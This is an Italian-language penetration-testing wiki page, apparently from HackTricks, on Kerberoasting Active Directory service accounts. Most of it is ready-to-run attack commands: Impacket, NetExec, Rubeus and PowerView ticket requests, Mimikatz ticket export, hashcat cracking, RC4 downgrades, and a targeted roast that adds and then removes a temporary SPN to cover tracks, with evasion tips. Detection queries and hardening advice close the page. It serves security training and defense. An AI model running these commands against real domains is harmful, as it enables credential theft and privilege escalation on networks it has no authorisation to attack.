# <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kerberoast-1"></span>Kerberoasting

Il Kerberoasting si concentra sull’acquisizione di ticket TGS, in particolare quelli relativi a servizi eseguiti con account utente in Active Directory (AD), escludendo gli account computer. La crittografia di questi ticket utilizza chiavi derivate dalle password degli utenti, consentendo di violare le credenziali offline. L’uso di un account utente come account di servizio è indicato da una proprietà ServicePrincipalName (SPN) non vuota.

Qualsiasi utente di dominio autenticato può richiedere ticket TGS, quindi non sono necessari privilegi speciali.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Punti chiave

- Prende di mira i ticket TGS dei servizi eseguiti con account utente (ovvero account con SPN impostato, non account computer).
- I ticket sono crittografati con una chiave derivata dalla password dell’account di servizio e possono essere violati offline.
- Non sono necessari privilegi elevati: qualsiasi account autenticato può richiedere ticket TGS.

> [!WARNING]
> La maggior parte degli strumenti pubblici preferisce richiedere ticket di servizio RC4-HMAC (etype 23), perché sono più veloci da violare rispetto ad AES. Gli hash TGS RC4 iniziano con `$krb5tgs$23$*`, quelli AES128 con `$krb5tgs$17$*` e quelli AES256 con `$krb5tgs$18$*`. Tuttavia, molti ambienti stanno passando a usare solo AES. Non dare per scontato che sia rilevante solo RC4.
> Inoltre, evita il Kerberoasting indiscriminato. Il comando kerberoast predefinito di Rubeus può interrogare e richiedere ticket per tutti gli SPN ed è rumoroso. Prima enumera e prendi di mira le entità principali di interesse.

### <span class="translation-source-anchor" id="service-account-secrets--kerberos-crypto-cost"></span>Segreti degli account di servizio e costo della crittografia Kerberos

Molti servizi sono ancora eseguiti con account utente che utilizzano password gestite manualmente. Il KDC crittografa i ticket di servizio con chiavi derivate da quelle password e consegna il testo cifrato a qualsiasi entità autenticata; il Kerberoasting consente quindi tentativi offline illimitati, senza blocchi dell’account né telemetria del controller di dominio. La modalità di crittografia determina il budget per gli attacchi di cracking:

| Modalità | Derivazione della chiave | Tipo di crittografia | Velocità approssimativa con RTX 5090* | Note |
| --- | --- | --- | --- | --- |
| AES + PBKDF2 | PBKDF2-HMAC-SHA1 con 4.096 iterazioni e un salt specifico per entità generato dal dominio + SPN | etype 17/18 (`$krb5tgs$17$`, `$krb5tgs$18$`) | ~6,8 milioni di tentativi/s | Il salt impedisce l’uso delle rainbow table, ma consente comunque di violare rapidamente le password brevi. |
| RC4 + hash NT | Un singolo MD4 della password (hash NT senza salt); Kerberos aggiunge solo un confounder di 8 byte per ticket | etype 23 (`$krb5tgs$23$`) | ~4,18 **miliardi** di tentativi/s | ~1000× più veloce di AES; gli aggressori forzano RC4 ogni volta che `msDS-SupportedEncryptionTypes` lo consente. |

*Benchmark di Chick3nman citati nell’[analisi di Kerberoasting di Matthew Green](https://blog.cryptographyengineering.com/2025/09/10/kerberoasting/).<sup>[[3]](#references)</sup>

Il confounder di RC4 randomizza solo il keystream; non aggiunge lavoro per ogni tentativo. A meno che gli account di servizio non usino segreti casuali (gMSA/dMSA, account macchina o stringhe gestite da vault), la velocità di compromissione dipende esclusivamente dalla potenza GPU disponibile. Imporre l’uso esclusivo di etype AES elimina il downgrade a un miliardo di tentativi al secondo, ma le password umane deboli restano vulnerabili a PBKDF2.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="attack"></span>Attacco

#### Linux

Un esempio pratico end-to-end che usa NetExec per richiedere ticket vulnerabili e Hashcat per decifrarli è disponibile nel riferimento [1].<sup>[[1]](#references)</sup>

```bash
# Metasploit Framework
msf> use auxiliary/gather/get_user_spns

# Impacket — request and save roastable hashes (prompts for password)
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN>/<USER> -outputfile hashes.kerberoast
# With NT hash
GetUserSPNs.py -request -dc-ip <DC_IP> -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER> -outputfile hashes.kerberoast
# Target a specific user’s SPNs only (reduce noise)
GetUserSPNs.py -request-user <samAccountName> -dc-ip <DC_IP> <DOMAIN>/<USER>

# NetExec — LDAP enumerate + dump $krb5tgs$23/$17/$18 blobs with metadata
netexec ldap <DC_FQDN> -u <USER> -p <PASS> --kerberoast kerberoast.hashes

# kerberoast by @skelsec (enumerate and roast)
# 1) Enumerate kerberoastable users via LDAP
kerberoast ldap spn 'ldap+ntlm-password://<DOMAIN>\\<USER>:<PASS>@<DC_IP>' -o kerberoastable
# 2) Request TGS for selected SPNs and dump
kerberoast spnroast 'kerberos+password://<DOMAIN>\\<USER>:<PASS>@<DC_IP>' -t kerberoastable_spn_users.txt -o kerberoast.hashes
```

Strumenti multifunzione che includono controlli di kerberoasting:

```bash
# ADenum: https://github.com/SecuProject/ADenum
adenum -d <DOMAIN> -ip <DC_IP> -u <USER> -p <PASS> -c
```

#### Windows

- Enumerare gli utenti vulnerabili al kerberoasting

```powershell
# Built-in
setspn.exe -Q */*   # Focus on entries where the backing object is a user, not a computer ($)

# PowerView
Get-NetUser -SPN | Select-Object serviceprincipalname

# Rubeus stats (AES/RC4 coverage, pwd-last-set years, etc.)
.\Rubeus.exe kerberoast /stats
```

- Tecnica 1: richiedere TGS ed estrarlo dalla memoria

```powershell
# Acquire a single service ticket in memory for a known SPN
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "<SPN>"  # e.g. MSSQLSvc/mgmt.domain.local

# Get all cached Kerberos tickets
klist

# Export tickets from LSASS (requires admin)
Invoke-Mimikatz -Command '"kerberos::list /export"'

# Convert to cracking formats
python2.7 kirbi2john.py .\some_service.kirbi > tgs.john
# Optional: convert john -> hashcat etype23 if needed
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$*\1*$\2/' tgs.john > tgs.hashcat
```

- Tecnica 2: strumenti automatici

```powershell
# PowerView — single SPN to hashcat format
Request-SPNTicket -SPN "<SPN>" -Format Hashcat | % { $_.Hash } | Out-File -Encoding ASCII hashes.kerberoast
# PowerView — all user SPNs -> CSV
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\kerberoast.csv -NoTypeInformation

# Rubeus — default kerberoast (be careful, can be noisy)
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
# Rubeus — target a single account
.\Rubeus.exe kerberoast /user:svc_mssql /outfile:hashes.kerberoast
# Rubeus — target admins only
.\Rubeus.exe kerberoast /ldapfilter:'(admincount=1)' /nowrap
```

> [!WARNING]
> Una richiesta TGS genera l’evento di sicurezza di Windows 4769 (È stato richiesto un ticket di servizio Kerberos).

### <span class="translation-source-anchor" id="opsec-and-aes-only-environments"></span>OPSEC e ambienti con solo AES

- Richiedi intenzionalmente RC4 per gli account senza AES:
  - Rubeus: `/rc4opsec` usa tgtdeleg per enumerare gli account senza AES e richiede ticket di servizio RC4.
  - Rubeus: `/tgtdeleg` con kerberoast attiva anche richieste RC4, quando possibile.<sup>[[6]](#references)</sup>
- Esegui il roast degli account con solo AES invece di fallire senza avviso:
  - Rubeus: `/aes` enumera gli account con AES abilitato e richiede ticket di servizio AES (etype 17/18).
  - Se possiedi già un TGT (PTT o proveniente da un file .kirbi), puoi usare `/ticket:<blob|path>` con `/spn:<SPN>` o `/spns:<file>` e saltare LDAP.
- Definizione degli obiettivi, limitazione della frequenza e riduzione del rumore:
  - Usa `/user:<sam>`, `/spn:<spn>`, `/resultlimit:<N>`, `/delay:<ms>` e `/jitter:<1-100>`.
  - Filtra gli account probabilmente vulnerabili alle password deboli usando `/pwdsetbefore:<MM-dd-yyyy>` (password meno recenti) oppure individua le OU privilegiate con `/ou:<DN>`.<sup>[[8]](#references)</sup>

Esempi (Rubeus):

```powershell
# Kerberoast only AES-enabled accounts
.\Rubeus.exe kerberoast /aes /outfile:hashes.aes
# Request RC4 for accounts without AES (downgrade via tgtdeleg)
.\Rubeus.exe kerberoast /rc4opsec /outfile:hashes.rc4
# Roast a specific SPN with an existing TGT from a non-domain-joined host
.\Rubeus.exe kerberoast /ticket:C:\\temp\\tgt.kirbi /spn:MSSQLSvc/sql01.domain.local
```

### <span class="translation-source-anchor" id="cracking"></span>Cracking delle password

```bash
# John the Ripper
john --format=krb5tgs --wordlist=wordlist.txt hashes.kerberoast

# Hashcat
# RC4-HMAC (etype 23)
hashcat -m 13100 -a 0 hashes.rc4 wordlist.txt
# AES128-CTS-HMAC-SHA1-96 (etype 17)
hashcat -m 19600 -a 0 hashes.aes128 wordlist.txt
# AES256-CTS-HMAC-SHA1-96 (etype 18)
hashcat -m 19700 -a 0 hashes.aes256 wordlist.txt
```

### <span class="translation-source-anchor" id="persistence--abuse"></span>Persistenza / abuso

Se controlli o puoi modificare un account, puoi renderlo vulnerabile al kerberoasting aggiungendo un SPN:

```powershell
Set-DomainObject -Identity <username> -Set @{serviceprincipalname='fake/WhateverUn1Que'} -Verbose
```

Declassa un account per abilitare RC4 e facilitare il cracking (richiede privilegi di scrittura sull'oggetto di destinazione):

```powershell
# Allow only RC4 (value 4) — very noisy/risky from a blue-team perspective
Set-ADUser -Identity <username> -Replace @{msDS-SupportedEncryptionTypes=4}
# Mixed RC4+AES (value 28)
Set-ADUser -Identity <username> -Replace @{msDS-SupportedEncryptionTypes=28}
```

#### <span class="translation-source-anchor" id="targeted-kerberoast-via-genericwritegenericall-over-a-user-temporary-spn"></span>Kerberoasting mirato tramite GenericWrite/GenericAll su un utente (SPN temporaneo)

Quando BloodHound mostra che hai il controllo su un oggetto utente (ad es. GenericWrite/GenericAll), puoi eseguire in modo affidabile un «roast mirato» di quell'utente specifico, anche se al momento non ha alcuno SPN:<sup>[[9]](#references)</sup>

- Aggiungi uno SPN temporaneo all'utente controllato per renderlo vulnerabile al roast.
- Richiedi per quello SPN un TGS-REP cifrato con RC4 (etype 23) per agevolare il cracking.
- Cracca l'hash `$krb5tgs$23$...` con hashcat.
- Rimuovi lo SPN per ridurre le tracce.

Windows (PowerView/Rubeus):

```powershell
# Add temporary SPN on the target user
Set-DomainObject -Identity <targetUser> -Set @{serviceprincipalname='fake/TempSvc-<rand>'} -Verbose

# Request RC4 TGS for that user (single target)
.\Rubeus.exe kerberoast /user:<targetUser> /nowrap /rc4

# Remove SPN afterwards
Set-DomainObject -Identity <targetUser> -Clear serviceprincipalname -Verbose
```

Comando Linux su una riga (targetedKerberoast.py automatizza aggiunta dello SPN -> richiesta del TGS (etype 23) -> rimozione dello SPN):<sup>[[2]](#references)</sup>

```bash
targetedKerberoast.py -d '<DOMAIN>' -u <WRITER_SAM> -p '<WRITER_PASS>'
```

Cracca l'output con il rilevamento automatico di hashcat (modalità 13100 per `$krb5tgs$23$`):

```bash
hashcat <outfile>.hash /path/to/rockyou.txt
```

Note sul rilevamento: l'aggiunta/rimozione di SPN genera modifiche alla directory (Event ID 5136/4738 sull'utente di destinazione) e la richiesta del TGS genera Event ID 4769. Valuta di limitare la frequenza e di effettuare subito la pulizia.

Qui puoi trovare strumenti utili per gli attacchi kerberoast: https://github.com/nidem/kerberoast

Se visualizzi questo errore da Linux: `Kerberos SessionError: KRB_AP_ERR_SKEW (Clock skew too great)` è dovuto a uno sfasamento dell’ora locale. Sincronizza con il DC:

- `ntpdate <DC_IP>` (deprecato in alcune distribuzioni)
- `rdate -n <DC_IP>`

### <span class="translation-source-anchor" id="kerberoast-without-a-domain-account-as-requested-sts"></span>Kerberoast senza un account di dominio (ST richiesti tramite AS)

Nel settembre 2022, Charlie Clark ha dimostrato che, se un principal non richiede la pre-autenticazione, è possibile ottenere un ticket di servizio tramite un KRB_AS_REQ appositamente creato, modificando il sname nel corpo della richiesta e ottenendo di fatto un ticket di servizio anziché un TGT. È simile all’AS-REP roasting e non richiede credenziali di dominio valide.

Per i dettagli, consulta l’articolo di Semperis “New Attack Paths: AS-requested ST”.<sup>[[10]](#references)</sup>

> [!WARNING]
> Devi fornire un elenco di utenti perché, senza credenziali valide, con questa tecnica non puoi eseguire query LDAP.

Linux

- Impacket (PR #1413):

```bash
GetUserSPNs.py -no-preauth "NO_PREAUTH_USER" -usersfile users.txt -dc-host dc.domain.local domain.local/
```

Windows

- Rubeus (PR #139):

```powershell
Rubeus.exe kerberoast /outfile:kerberoastables.txt /domain:domain.local /dc:dc.domain.local /nopreauth:NO_PREAUTH_USER /spn:TARGET_SERVICE
```

Correlati

Se stai prendendo di mira utenti vulnerabili all’AS-REP roasting, consulta anche:

{{#ref}}
asreproast.md
{{#endref}}

### <span class="translation-source-anchor" id="detection"></span>Rilevamento

Il kerberoasting può essere furtivo. Cerca l’ID evento 4769 nei DC e applica filtri per ridurre il rumore:

- Escludi il nome del servizio `krbtgt` e i nomi dei servizi che terminano con `$` (account computer).
- Escludi le richieste provenienti dagli account macchina (`*$$@*`).
- Considera solo le richieste riuscite (codice di errore `0x0`).
- Monitora i tipi di crittografia: RC4 (`0x17`), AES128 (`0x11`), AES256 (`0x12`). Non generare avvisi solo per `0x17`.

Esempio di analisi iniziale con PowerShell:

```powershell
Get-WinEvent -FilterHashtable @{Logname='Security'; ID=4769} -MaxEvents 1000 |
  Where-Object {
    ($_.Message -notmatch 'krbtgt') -and
    ($_.Message -notmatch '\$$') -and
    ($_.Message -match 'Failure Code:\s+0x0') -and
    ($_.Message -match 'Ticket Encryption Type:\s+(0x17|0x12|0x11)') -and
    ($_.Message -notmatch '\$@')
  } |
  Select-Object -ExpandProperty Message
```

Altre idee:

- Stabilisci una baseline del normale utilizzo degli SPN per host/utente; genera un avviso in caso di picchi elevati di richieste SPN distinti provenienti da un singolo principal.
- Segnala un uso insolito di RC4 nei domini con AES rafforzato.

### <span class="translation-source-anchor" id="mitigation--hardening"></span>Mitigazione / Rafforzamento

- Usa gMSA/dMSA o account computer per i servizi. Gli account gestiti hanno password casuali di oltre 120 caratteri e le ruotano automaticamente, rendendo impraticabile il cracking offline.<sup>[[7]](#references)</sup>
- Imponi AES per gli account di servizio impostando `msDS-SupportedEncryptionTypes` solo su AES (decimale 24 / esadecimale 0x18), quindi ruota la password affinché vengano derivate le chiavi AES.<sup>[[7]](#references)</sup>
- Ove possibile, disabilita RC4 nel tuo ambiente e monitora i tentativi di utilizzo di RC4. Sui DC puoi usare il valore del Registro di sistema `DefaultDomainSupportedEncTypes` per impostare i valori predefiniti per gli account per i quali non è impostato `msDS-SupportedEncryptionTypes`. Esegui test approfonditi.
- Rimuovi gli SPN non necessari dagli account utente.<sup>[[7]](#references)</sup>
- Se non è possibile usare account gestiti, usa password lunghe e casuali per gli account di servizio (almeno 25 caratteri); vieta le password comuni ed esegui controlli regolari.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HTB: Breach – Kerberoast LDAP con NetExec e cracking con hashcat nella pratica](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [ShutdownRepo/targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
- [3] [Matthew Green – Kerberoasting: attacchi a basso costo e ad alto impatto con la crittografia Kerberos legacy (2025-09-10)](https://blog.cryptographyengineering.com/2025/09/10/kerberoasting/)
- [4] [Kerberos (II): come attaccare Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [5] [ired.team – Abuso di Kerberos in Active Directory: T1208 Kerberoasting](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1208-kerberoasting)
- [6] [ired.team – Kerberoasting: richiesta di TGS crittografati con RC4 quando AES è abilitato](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberoasting-requesting-rc4-encrypted-tgs-when-aes-is-enabled)
- [7] [Microsoft Security Blog (2024-10-11) – Indicazioni di Microsoft per contribuire a mitigare il Kerberoasting](https://www.microsoft.com/en-us/security/blog/2024/10/11/microsofts-guidance-to-help-mitigate-kerberoasting/)
- [8] [SpecterOps – Documentazione del comando kerberoast di Rubeus](https://docs.specterops.io/ghostpack-docs/Rubeus-mdx/commands/roasting/kerberoast)
- [9] [HTB: Delegate — credenziali SYSVOL → Kerberoast mirato → delega non vincolata → DCSync per ottenere DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [10] [Semperis – Nuovi percorsi di attacco? Ticket di servizio richiesti da AS (Charlie Clark, settembre 2022)](https://www.semperis.com/blog/new-attack-paths-as-requested-sts/)

{{#include ../../banners/hacktricks-training.md}}
